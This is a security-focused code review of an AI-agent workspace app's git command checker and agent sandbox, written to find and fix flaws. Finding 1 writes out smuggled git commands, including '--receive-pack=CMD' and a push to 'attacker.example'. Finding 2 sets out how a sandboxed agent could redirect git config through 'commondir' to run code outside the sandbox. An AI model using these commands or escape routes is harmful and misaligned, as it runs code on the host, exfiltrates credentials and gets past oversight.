# v0.4.0 review round 2

Base `c2039bf02` (main at v0.3.40 close, last reviewed). Tip `4ee16ecf8`. Full diff `c2039bf02..4ee16ecf8`; round 1
fixer commits (`1cd114461..4ee16ecf8`, plus `343999cd8`) read line by line.

Counts: 3 important, 0 pre_existing, 6 nits. Dimension 4 (duplication, dead code): no stale action, setting or symbol
names left in code, docs, i18n or contracts (`git grep` of every removed name); one doc claim is false (folded into 2).

1. **important**: `apps/kira-space/internal/execcmd/git.go:144-150` (`gitFlagValue`). A long flag is matched against
   `valLong` after `strings.TrimPrefix(name, "no-")`, so `--no-recurse-submodules`, `--no-push-option` (push),
   `--no-filter`, `--no-negotiation-tip`, `--no-depth` (fetch, clone) count as value flags and `parseFlags` consumes the
   next element. Git reads every `--no-X` without a value. The consumed element skips `gitDenied` and the positional
   checks. Probed on the tip (`ParseGit`, all accepted, `err=nil`):
   - `git push --no-recurse-submodules --receive-pack=CMD origin main`: Kira sees remote `origin`, branch `main`; git
     runs `CMD` on the host for a remote with a local path URL (reproduced with a bare repo: the command ran).
     `--exec=`, `--upload-pack=` (fetch), `--repo=` pass the same way.
   - `git push --no-recurse-submodules https://attacker.example/x origin main`: Kira judges and shows remote `origin`,
     branch `main`; git pushes refspecs `origin` and `main` to the URL with the host's credential helper.
   - `git clone --no-depth --reference=/any/repo https://h/o/r`: `planClone` puts the flags before `--`, so git reads
     objects of any local repo into a clone the agent can read.
   Fix: classify `--no-X` as a value-less flag (return 0, still run `gitDenied` on it), never consume after a `no-`
   form; run `gitDenied` on any consumed value that starts with `-` as defence in depth. Add the three cases above to
   `TestParseGit` refusal or pass tables.

2. **important** (security; widened by P917 and the round 1 sandbox fix): `internal/agentsandbox/profile.go:211-221`
   (`gitRules`) grants file-write on each git common dir minus `hooks/` and `config`, and every task repo now gets that
   grant (`Places.GitRoots`). Git takes its config from elsewhere through files that stay writable:
   - `<common>/commondir` (git reads it in any gitdir, not only linked ones). Reproduced: writing `.git/commondir` to a
     folder whose `config` sets `core.fsmonitor` made a plain `git status` in the main checkout run the command.
   - `<common>/worktrees/<name>/commondir` and `gitdir` of every worktree, other tasks' included.
   - the worktree's own `.git` pointer file (inside the writable worktree).
   A sandboxed agent writes one of these from Bash; then exec git (`runPlanned`, host side), Kira's own background
   git on the repo and the user's git in the main checkout read an agent-written config (`core.fsmonitor`,
   `core.sshCommand`, `credential.helper`, `remote.*.url`): code runs outside the sandbox. `hooksPath` override does
   not cover this. `GitLayout.linkedProtected` lists the pointer files but its comment says "The profile does not use
   it"; `docs/architecture/studio-mcp.md:96` claims the redirect list is "same list the profile emits", which is
   false. Fix: deny `commondir`, `gitdir`, `config.worktree` in the common dir and in every `worktrees/*/` (Seatbelt
   `regex`), and the pointer `.git` of each granted worktree (`linkedProtected`); better, narrow the grant to what
   `git worktree add/remove` needs (`objects`, `refs`, `packed-refs`, `logs`, `worktrees`). In `runPlanned` set
   `GIT_DIR` and `GIT_COMMON_DIR` from Kira's own repo record so exec git ignores pointer files. Add a Seatbelt golden
   and a `TestSandbox*` case that writes `.git/commondir`. Fix the doc sentence.

3. **important** (regression from round 1 fix `4dc87097d`): `apps/kira-space/internal/ade/gonerow.go:57-60`. A row is
   kept when its local branch has any `WorktreePath`. Git keeps reporting `%(worktreepath)` for a worktree whose folder
   was deleted until `git worktree prune` (reproduced: `rm -rf` of a linked worktree, `for-each-ref` still prints the
   gone path). Kira runs no prune. So a row whose folder was removed with `rm -rf`, Finder or an agent's `rm` never
   leaves the task, merged or deleted, which is the P917 row ("worktree is gone"). Flow tests only use
   `git worktree remove`, which deregisters. Fix: treat `WorktreePath` as "moved" only when it differs from the row's
   own path and the folder exists; add a `TestPassiveGitWorktreeGone` case that deletes the folder without git.

4. **nit**: `apps/kira-space/internal/execcmd/git.go:174,193,293` (`gitShortValue = "boj"`) is a second, verb-blind
   copy of `gitFlagSpecs[verb].valShort` (`sXj` for pull, `oj` for fetch, `o` for push and ls-remote). `gitDenied` and
   `gitCluster` stop a cluster at the wrong letter for any verb but clone. No bypass today (no short denials outside
   clone and ls-remote), but a future short denial on push or pull would misread `-oX`. Fix: use the verb's
   `valShort` in both.

5. **nit**: `apps/kira-space/internal/execcmd/git.go:263-277`. Negated known flags are not recorded:
   `push --delete --no-delete origin x` classifies as `GitPushDelete` (card shows delete) while git pushes `x`;
   `--force-with-lease --no-force-with-lease --force` keeps `Lease` set. The approval card misstates what runs. Fix:
   a `--no-` form of a known flag removes the canonical entry (`delete(a.f, canon)`).

6. **nit**: `apps/kira-space/internal/ade/gitintercept.go:351-354` (`repoRootOfDir`). The first registered repo whose
   root holds `dir` wins, in list order. With one registered repo inside another (a submodule checkout registered on
   its own), exec git in the inner repo runs at the outer root and the rule target is the outer repo. Fix: pick the
   deepest matching root, as `best` already does for worktrees.

7. **nit** (performance): `apps/kira-space/internal/ade/basefollow.go:66-71`. The memo key hashes every inventory ref
   per followed row per pass, so any ref move (a fetch of unrelated remote branches, tags, other tasks' rows) re-runs
   `loadTaskCtx` and `baseCands` for every followed row; cost is rows x refs per pass. Fix: key on the candidates only
   (main tip, current base tip, the task's live row tips), or hash the inventory once per pass.

8. **nit**: `apps/kira-space/internal/ade/taskwatch.go:390-414` (`writer`). With two agents in an open tool window at
   once (one in a long Bash call), every save goes to the first by sorted caller key, so handover and note authorship
   can name the wrong agent. Fix direction: when more than one window is active, keep the save as disk drift (banner)
   instead of guessing, or document the tie rule in `task-files.md`.

9. **nit**: `internal/agentmcp/space.go:6`. `github.com/kirathecat/kira-studio/internal/loginshell` sits inside the
   stdlib import group. Fix: move it to the module group.
